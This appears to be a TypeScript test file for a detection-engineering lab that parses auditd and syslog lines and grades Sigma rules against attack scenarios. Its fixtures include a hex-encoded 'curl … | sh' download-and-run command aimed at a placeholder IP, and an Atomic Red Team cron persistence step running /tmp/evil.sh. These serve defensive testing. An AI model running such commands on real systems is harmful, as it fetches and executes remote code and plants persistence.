/** The lab's parsers and scenario grading, on lines captured from the guest (lab/vm). */
import * as yaml from "js-yaml";
import { beforeAll, describe, expect, it } from "bun:test";
import { readFileSync, readdirSync } from "node:fs";
import { join } from "node:path";
import { fileURLToPath } from "node:url";
import { correlate, evaluate, initSync } from "@/lib/rsigma-wasm/pkg/rsigma_wasm";
import { parseAuditLine, ProcessAssembler } from "@/lib/lab/audit";
import { Ingest, eventsFor, type LabEvent } from "@/lib/lab/ingest";
import { extractLiveBlocks } from "@/lib/docsExamples";
import { atomicToScenario } from "@/lib/lab/atomic";
import { labExport } from "@/lib/lab/export";
import { VM_IMAGE, VM_TEMPLATE, parseVm, scenarioFiles, testScenario } from "@/lib/lab/files";
import { detect, lintRule, parseRules, type CorrelateRules, type EvaluateRules } from "@/lib/lab/rules";
import { missingCommands, parseScenario, regrade, runScenario, scenarioOutcome, type Guest } from "@/lib/lab/scenario";
import { LineBuffer, parseSyslogLine } from "@/lib/lab/syslog";

const syslog = (app: string, msg: string, pri = 38) => `<${pri}>1 2026-12-20T16:31:44.120+00:00 lab ${app} 1610 - - ${msg}`;
const audit = (record: string) => syslog("audit", record, 182).replace(" 1610 ", " - ");

const EXEC = [
  'type=SYSCALL msg=audit(1797784300.100:41): arch=40000003 syscall=11 success=yes exit=0 a0=b7f a1=b7e a2=b7d a3=b7c items=2 ppid=1595 pid=1613 auid=4294967295 uid=0 gid=0 tty=ttyS0 comm="sh" exe="/bin/busybox" key="exec"\x1dARCH=i386 SYSCALL=execve UID="root"',
  'type=EXECVE msg=audit(1797784300.100:41): argc=3 a0="sh" a1="-c" a2=6375726C202D7320687474703A2F2F3139382E35312E3130302E372F692E7368207C207368',
  'type=CWD msg=audit(1797784300.100:41): cwd="/root"',
  'type=PATH msg=audit(1797784300.100:41): item=0 name="/bin/sh" inode=10 nametype=NORMAL',
  "type=PROCTITLE msg=audit(1797784300.100:41): proctitle=7368002D63006375726C",
  'type=SYSCALL msg=audit(1797784300.200:42): arch=40000003 syscall=11 success=yes exit=0 items=2 ppid=1613 pid=1614 uid=0 comm="curl" exe="/usr/bin/curl" key="exec"',
  'type=EXECVE msg=audit(1797784300.200:42): argc=3 a0="curl" a1="-s" a2="http://198.51.100.7/i.sh"',
  'type=PROCTITLE msg=audit(1797784300.200:42): proctitle="curl"',
];

describe("syslog", () => {
  it("parses an RFC 5424 line", () => {
    expect(parseSyslogLine(syslog("sshd-session", "Invalid user oracle from 127.0.0.1 port 33064"))).toEqual({
      facility: "auth",
      severity: "info",
      time: "2026-12-20T16:31:44.120+00:00",
      host: "lab",
      app: "sshd-session",
      pid: "1610",
      message: "Invalid user oracle from 127.0.0.1 port 33064",
    });
  });

  it("rejects boot noise", () => {
    expect(parseSyslogLine("[    0.087161] audit: enabled")).toBeNull();
    expect(parseSyslogLine("<999>1 x")).toBeNull();
  });

  it("splits serial bytes into lines", () => {
    const lines: string[] = [];
    const buffer = new LineBuffer((l) => lines.push(l));
    for (const byte of new TextEncoder().encode("one\n\ntwo é\npartial")) buffer.push(byte);
    expect(lines).toEqual(["one", "two é"]);
  });
});

describe("audit records", () => {
  it("decodes hex-encoded arguments and keeps the SYSCALL record's numeric a0", () => {
    expect(parseAuditLine(EXEC[1])!.fields.a2).toBe("curl -s http://198.51.100.7/i.sh | sh");
    expect(parseAuditLine(EXEC[0])!.fields).toMatchObject({ a0: "b7f", exe: "/bin/busybox", key: "exec", UID: "root" });
    expect(parseAuditLine(EXEC[4])!.fields.proctitle).toBe("sh -c curl");
  });

  it("builds process_creation events with the parent's command line", () => {
    const assembler = new ProcessAssembler();
    const out = EXEC.map((l) => assembler.push(parseAuditLine(l)!)).filter((e) => e !== null);
    expect(out).toEqual([
      {
        Image: "/bin/busybox",
        CommandLine: "sh -c curl -s http://198.51.100.7/i.sh | sh",
        ProcessId: 1613,
        ParentProcessId: 1595,
        User: "root",
        CurrentDirectory: "/root",
        AuditKey: "exec",
      },
      {
        Image: "/usr/bin/curl",
        CommandLine: "curl -s http://198.51.100.7/i.sh",
        ProcessId: 1614,
        ParentProcessId: 1613,
        ParentImage: "/bin/busybox",
        ParentCommandLine: "sh -c curl -s http://198.51.100.7/i.sh | sh",
        User: "0",
        AuditKey: "exec",
      },
    ]);
  });
});

describe("ingest", () => {
  const ingest = new Ingest();
  const events = [
    ...ingest.line(syslog("sshd-session", "Invalid user oracle from 127.0.0.1 port 33064")),
    ...ingest.line(syslog("useradd", "new user: name=svc-backup, UID=1001", 86)),
    ...EXEC.flatMap((l) => ingest.line(audit(l))),
    ...ingest.line("not syslog"),
  ];

  it("numbers events in order and counts dropped lines", () => {
    expect(events.map((e) => e.id)).toEqual(events.map((_, i) => i + 1));
    expect(events.filter((e) => e.source === "process_creation")).toHaveLength(2);
    expect(events.filter((e) => e.source === "auditd")).toHaveLength(EXEC.length);
    expect(ingest.dropped).toBe(1);
  });

  it("routes a rule's logsource to the events it reads", () => {
    const count = (logsource: Record<string, string>) => eventsFor(logsource, events).length;
    expect(count({ product: "linux", service: "sshd" })).toBe(1);
    expect(count({ product: "linux", service: "auth" })).toBe(2);
    expect(count({ product: "linux", service: "auditd" })).toBe(EXEC.length);
    expect(count({ product: "linux", category: "process_creation" })).toBe(2);
    expect(count({ product: "windows", category: "process_creation" })).toBe(0);
  });
});

describe("scenarios", () => {
  const dir = fileURLToPath(new URL("../../../../lab/scenarios", import.meta.url));
  const scenarios = readdirSync(dir)
    .filter((f) => f.endsWith(".yml"))
    .map((f) => parseScenario(readFileSync(join(dir, f), "utf8")));

  beforeAll(() => {
    initSync({ module: readFileSync(fileURLToPath(new URL("../../rsigma-wasm/pkg/rsigma_wasm_bg.wasm", import.meta.url))) });
  });

  const evaluateRule: EvaluateRules = async (rules, rows) => {
    const result = JSON.parse(evaluate(rules, JSON.stringify(rows), "[]", "[]")) as {
      matches?: { index: number; matched_rules: { rule_title: string }[] }[];
      error?: string;
    };
    return { matches: (result.matches ?? []).map((m) => ({ index: m.index, titles: m.matched_rules.map((r) => r.rule_title) })), error: result.error };
  };

  it("parse, with unique ids and rules rsigma accepts", async () => {
    expect(scenarios.length).toBeGreaterThan(3);
    expect(new Set(scenarios.map((s) => s.id)).size).toBe(scenarios.length);
    for (const s of scenarios) expect((await evaluateRule(s.rule, [{ message: "x" }])).error ?? null).toBeNull();
  });

  /** A guest that answers each command with canned lines, and the runner's markers as the real one does. */
  function fakeGuest(replies: Record<string, string[]>, printed: Record<string, string> = {}, files: Record<string, string> = {}): Guest {
    const ingest = new Ingest();
    const log: LabEvent[] = [];
    let serial = 100;
    const exec = (command: string) => [
      `type=SYSCALL msg=audit(1797784300.100:${++serial}): syscall=11 success=yes ppid=1 pid=${serial} uid=0 exe="/bin/busybox" key="exec"`,
      `type=EXECVE msg=audit(1797784300.100:${serial}): argc=${command.split(" ").length} ${command
        .split(" ")
        .map((a, i) => `a${i}="${a}"`)
        .join(" ")}`,
      `type=PROCTITLE msg=audit(1797784300.100:${serial}): proctitle="x"`,
    ];
    return {
      async run(command) {
        for (const l of exec(command)) log.push(...ingest.line(audit(l)));
        if (command.startsWith("logger -t lab-marker ")) log.push(...ingest.line(syslog("lab-marker", command.split(" ")[3], 13)));
        for (const l of replies[command] ?? []) log.push(...ingest.line(l));
        return printed[command] ?? "";
      },
      async writeFile(path, content) {
        files[path] = content;
      },
      events: () => log,
      waitFor: async (predicate) => {
        if (!predicate(log)) throw new Error("timeout");
      },
    };
  }

  it("runs the docs page's own rule where a test names a page", () => {
    const linked = scenarios.filter((s) => s.page);
    expect(linked.length).toBeGreaterThan(2);
    for (const s of linked) {
      const [page, section] = s.page!.split("#");
      const markdown = readFileSync(fileURLToPath(new URL(`../../../docs/pages/${page}.md`, import.meta.url)), "utf8");
      const block = extractLiveBlocks(markdown).find((b) => b.section?.id === section);
      expect(block, `${s.id}: ${s.page} has no live block`).toBeDefined();
      expect(yaml.load(s.rule), `${s.id}: the rule differs from ${s.page}`).toEqual(yaml.load(block!.rule));
      // The page links back to the test
      expect(markdown, `${page} has no link to /?lab=${s.id}`).toContain(`(/?lab=${s.id})`);
    }
  });

  it("grades each step on the events its command produced", async () => {
    const scenario = scenarios.find((s) => s.id === "ssh-invalid-user")!;
    const guest = fakeGuest({ [scenario.steps[0].run]: [syslog("sshd-session", "Invalid user oracle from 127.0.0.1 port 33064")] });
    const result = await runScenario(scenario, guest, evaluateRule);
    expect(result.steps.map((s) => [s.fired, s.pass, s.events.length, s.window.length])).toEqual([
      [true, true, 1, 5],
      [false, true, 0, 4],
    ]);
    expect(result.steps[0].detections.map((d) => [d.rule.title, d.events.length])).toEqual([["SSH Login Attempt With An Unknown User", 1]]);
    expect(scenarioOutcome(result).ok).toBe(true);
  });

  const correlateRule: CorrelateRules = async (rules, rows) => {
    const result = JSON.parse(correlate(rules, JSON.stringify(rows), "[]", "[]", "")) as {
      correlations?: { index: number; rule_title: string }[];
      error?: string;
    };
    return { fired: (result.correlations ?? []).map((c) => ({ index: c.index, title: c.rule_title })), error: result.error ?? undefined };
  };

  it("grades a correlation rule, and keeps the rule it counts from alerting alone", async () => {
    const shipped = scenarios.find((s) => s.id === "ssh-guessing")!;
    // The loop is a script in the guest: the fake guest answers a one-line command
    const scenario = { ...shipped, steps: [shipped.steps[0], { ...shipped.steps[1], run: "guess five names" }] };
    const invalid = (user: string) => syslog("sshd-session", `Invalid user ${user} from 127.0.0.1 port 33064`);
    const guest = fakeGuest({
      [scenario.steps[0].run]: [invalid("oracle")],
      [scenario.steps[1].run]: ["admin", "test", "deploy", "postgres", "ubuntu"].map(invalid),
    });
    const result = await runScenario(scenario, guest, evaluateRule, { correlate: correlateRule });
    expect(result.ruleErrors).toEqual([]);
    expect(result.steps.map((s) => [s.fired, s.pass])).toEqual([
      [false, true],
      [true, true],
    ]);
    expect(result.steps[1].detections.map((d) => d.rule.title)).toEqual(["SSH User Name Guessing"]);

    // The export checks the correlation on the counted rule's events, without that rule's own matches
    const check = labExport([result]).find((f) => f.path === "check.sh")!.content;
    expect(check).toContain(`skip='"name": "ssh_unknown_user"' check silent tests/ssh-guessing/step-1.sshd.ndjson rules/ssh-guessing --service sshd`);
    expect(check).toContain(`check fire   tests/ssh-guessing/step-2.sshd.ndjson`);
    expect(scenarioFiles(scenario).rules.map((r) => r.type)).toEqual(["sigma", "correlation"]);

    const unknown = { ...scenario, rule: scenario.rule.replace("- ssh_unknown_user", "- ssh_typo") };
    const broken = await runScenario(unknown, guest, evaluateRule, { correlate: correlateRule });
    expect(broken.ruleErrors).toEqual([`SSH User Name Guessing: no rule has the id or name "ssh_typo"`]);
  });

  it("reads the commands a shell did not find", () => {
    expect(missingCommands("sh: pw: not found\r\n")).toEqual(["pw"]);
    expect(missingCommands("/var/lab/step3-abc.sh: line 2: systemctl: not found\r\nok\r\n-sh: sysrc: not found\r\n")).toEqual(["systemctl", "sysrc"]);
    expect(missingCommands("bash: line 1: ufw: command not found\nbash: ufw: command not found\n")).toEqual(["ufw"]);
    expect(missingCommands("cat: can't open 'x': No such file or directory\nuser not found\n")).toEqual([]);
  });

  it("does not grade a silent step whose command the guest does not have, and keeps a prerequisite's events out", async () => {
    const scenario = scenarios.find((s) => s.id === "ssh-invalid-user")!;
    const first = { ...scenario.steps[0], run: "pw useradd x", prereq: "make ready" };
    const invalid = syslog("sshd-session", "Invalid user oracle from 127.0.0.1 port 33064");
    const guest = fakeGuest({ "make ready": [invalid] }, { "pw useradd x": "sh: pw: not found\r\n" });
    const result = await runScenario({ ...scenario, steps: [first, scenario.steps[1]] }, guest, evaluateRule);
    expect(result.steps[0]).toMatchObject({ fired: false, pass: null, missing: ["pw"] });
    expect(scenarioOutcome(result).ok).toBe(true);
    expect((await regrade(scenario, result, evaluateRule)).steps[0]).toMatchObject({ pass: null, missing: ["pw"] });
  });

  it("fails a scenario whose rule stays silent, and a gap scenario that passes", async () => {
    const scenario = scenarios.find((s) => s.id === "ssh-invalid-user")!;
    const silent = await runScenario(scenario, fakeGuest({}), evaluateRule);
    expect(scenarioOutcome(silent).ok).toBe(false);
    expect(scenarioOutcome({ ...silent, scenario: { ...scenario, gap: "reason" } }).ok).toBe(true);
    const passing = await runScenario(scenario, fakeGuest({ [scenario.steps[0].run]: [syslog("sshd", "Invalid user x")] }), evaluateRule);
    expect(scenarioOutcome({ ...passing, scenario: { ...scenario, gap: "reason" } }).ok).toBe(false);
  });

  describe("workspace files", () => {
    const scenario = () => scenarios.find((s) => s.id === "download-piped-to-shell")!;

    it("splits a scenario into a test file and rule files, and joins them again", () => {
      const original = scenario();
      const { test, rules } = scenarioFiles(original);
      expect(test.content).not.toContain("detection:");
      expect(rules.length).toBeGreaterThan(0);
      const joined = testScenario(test.name, test.content, rules.map((rule) => rule.content).join("\n---\n"));
      expect(joined.id).toBe(test.name);
      expect(joined.steps).toEqual(original.steps);
      expect(parseRules(joined.rule).map((rule) => rule.title)).toEqual(parseRules(original.rule).map((rule) => rule.title));
    });

    it("reads a VM file, with the plain image for an empty one", () => {
      expect(parseVm("")).toEqual({ image: VM_IMAGE, network: false, files: {}, setup: [] });
      expect(parseVm(VM_TEMPLATE).network).toBe(false);
      const vm = parseVm(`image: ${VM_IMAGE}\nnetwork: fetch\nfiles:\n  /etc/motd: hello\nsetup:\n  - adduser -D alice\n`);
      expect(vm).toEqual({ image: VM_IMAGE, network: true, files: { "/etc/motd": "hello" }, setup: ["adduser -D alice"] });
    });

    it("rejects a VM file the guest cannot honour", () => {
      expect(() => parseVm("image: debian-12")).toThrow();
      expect(() => parseVm("network: wisp")).toThrow();
      expect(() => parseVm("files:\n  motd: x")).toThrow();
    });

    it("exports step events and a check script beside the workspace's rules", async () => {
      const result = await runScenario(scenario(), fakeGuest({}), evaluateRule);
      const files = labExport([result], { sharedRules: true });
      const paths = files.map((file) => file.path);
      expect(paths).toContain("check.sh");
      expect(paths.every((path) => path === "check.sh" || /^tests\/[^/]+\/step-\d+\.[a-z_]+\.ndjson$/.test(path))).toBe(true);
      const check = files.find((file) => file.path === "check.sh")!.content;
      expect(check).toContain("-P '*.yaml'");
      expect(check).toContain("sigma match");
    });
  });
});

describe("log store", () => {
  it("stores events and answers read queries over the views", async () => {
    const { default: init } = await import("@sqlite.org/sqlite-wasm");
    const { LogStore } = await import("@/lib/lab/store");
    const store = LogStore.open(await init());
    const ingest = new Ingest();
    store.insert([...ingest.line(syslog("useradd", "new user: name=svc-backup", 86)), ...EXEC.flatMap((l) => ingest.line(audit(l)))]);
    expect(store.count()).toBe(1 + EXEC.length + 2);
    expect(store.query("SELECT Image, CommandLine FROM process_creation ORDER BY id").rows).toEqual([
      ["/bin/busybox", "sh -c curl -s http://198.51.100.7/i.sh | sh"],
      ["/usr/bin/curl", "curl -s http://198.51.100.7/i.sh"],
    ]);
    expect(store.query("SELECT program, facility FROM syslog").rows).toEqual([["useradd", "authpriv"]]);
    expect(() => store.query("DELETE FROM events")).toThrow("SELECT");
    store.close();
  });
});

describe("rules", () => {
  const evaluateRule: EvaluateRules = async (rules, rows) => {
    const result = JSON.parse(evaluate(rules, JSON.stringify(rows), "[]", "[]")) as {
      matches?: { index: number; matched_rules: { rule_title: string }[] }[];
      error?: string;
    };
    return { matches: (result.matches ?? []).map((m) => ({ index: m.index, titles: m.matched_rules.map((r) => r.rule_title) })), error: result.error };
  };
  const rule = (title: string, logsource: string, detection: string) =>
    `title: ${title}\nlogsource:\n    product: linux\n    ${logsource}\ndetection:\n${detection}\n    condition: selection\nlevel: low`;
  const PACK = [
    rule("Curl Run", "category: process_creation", "    selection:\n        Image|endswith: '/curl'"),
    rule("Shell Run", "category: process_creation", "    selection:\n        CommandLine|startswith: 'sh '"),
    rule("New Account", "service: auth", "    selection:\n        - 'new user'"),
    rule("Windows Only", "category: registry_set", "    selection:\n        TargetObject|contains: 'Run'"),
  ].join("\n---\n");

  it("splits multi-document YAML and skips documents without a detection", () => {
    expect(parseRules(`${PACK}\n---\n# a comment\n---\ntitle: Not A Rule\n`).map((r) => r.title)).toEqual([
      "Curl Run",
      "Shell Run",
      "New Account",
      "Windows Only",
    ]);
  });

  it("evaluates each rule on the events its logsource reads", async () => {
    const ingest = new Ingest();
    const events = [...ingest.line(syslog("useradd", "new user: name=svc-backup", 86)), ...EXEC.flatMap((l) => ingest.line(audit(l)))];
    const { detections, read, errors } = await detect(parseRules(PACK), events, evaluateRule);
    expect(errors).toEqual([]);
    expect(detections.map((d) => [d.rule.title, d.events.map((e) => e.source)])).toEqual([
      ["Curl Run", ["process_creation"]],
      ["Shell Run", ["process_creation"]],
      ["New Account", ["syslog"]],
    ]);
    expect(read.map((e) => e.source).sort()).toEqual(["process_creation", "process_creation", "syslog"]);
  });

  it("lints what the evaluator would skip without a word", () => {
    const lint = (detection: string) =>
      lintRule(parseRules(rule("R", "category: process_creation", detection).replace("condition: selection", "condition: selection and not filter*"))[0]);
    expect(lint("    selection:\n        Image|endswith: '/curl'\n    filter_main:\n        User: root")).toBeNull();
    expect(lint("    selection:\n        Image|endswith: '/curl'")).toBe('the condition names "filter*", which the detection does not define');
    expect(lint("    selection:\n        Image|endwith: '/curl'\n    filter_x:\n        User: root")).toBe('unknown modifier "endwith" on Image');
  });
});

describe("atomic import", () => {
  const TECHNIQUE = `attack_technique: T1053.003
display_name: 'Scheduled Task/Job: Cron'
atomic_tests:
- name: Replace crontab
  supported_platforms: [linux, macos]
  input_arguments:
    command: { default: /tmp/evil.sh }
    tmp_cron: { default: /tmp/persistevil }
  executor:
    name: sh
    command: |
      crontab -l > /tmp/notevil
      echo "* * * * * #{command}" > #{tmp_cron} && crontab #{tmp_cron}
    cleanup_command: crontab /tmp/notevil
- name: Windows task
  supported_platforms: [windows]
  executor: { name: command_prompt, command: schtasks }
- name: Manual step
  supported_platforms: [linux]
  executor: { name: manual, steps: do it }
`;

  it("keeps the Linux tests with a shell executor and fills in default arguments", () => {
    const { scenario, skipped } = atomicToScenario(TECHNIQUE);
    expect(skipped).toEqual([
      { name: "Windows task", reason: "for windows" },
      { name: "Manual step", reason: "manual executor" },
    ]);
    expect(scenario).toMatchObject({ id: "atomic-T1053.003", attack: "T1053.003", origin: "atomic", pack: "sigmahq-linux" });
    expect(scenario!.steps).toEqual([
      {
        name: "Replace crontab",
        run: 'crontab -l > /tmp/notevil\necho "* * * * * /tmp/evil.sh" > /tmp/persistevil && crontab /tmp/persistevil',
        shell: "sh",
        expect: "fire",
        cleanup: "crontab /tmp/notevil",
      },
    ]);
  });

  it("turns a test's dependencies into a script that runs before the step", () => {
    const { scenario } = atomicToScenario(`attack_technique: T1053.002
display_name: At
atomic_tests:
  - name: At job
    supported_platforms: [linux]
    input_arguments:
      spec: { default: now + 1 minute }
    dependency_executor_name: sh
    dependencies:
      - description: at is installed
        prereq_command: which at
        get_prereq_command: echo 'install at'
    executor:
      name: sh
      command: 'echo id | at #{spec}'
  - name: PowerShell dependency
    supported_platforms: [linux]
    dependency_executor_name: powershell
    dependencies:
      - description: a module
        prereq_command: Get-Module x
        get_prereq_command: Install-Module x
    executor:
      name: bash
      command: id
`);
    expect(scenario!.steps[0].prereq).toBe("if ! (\nwhich at\n) >/dev/null 2>&1; then\necho 'install at'\nfi");
    expect(scenario!.steps[0].run).toBe("echo id | at now + 1 minute");
    expect(scenario!.steps[1].prereq).toBeUndefined();
    expect(scenario!.steps[1].note).toBe("Has prerequisites for powershell, which the lab does not run");
  });

  it("rejects a file that is not a technique", () => {
    expect(() => atomicToScenario("title: A Sigma Rule")).toThrow("Atomic Red Team");
  });
});
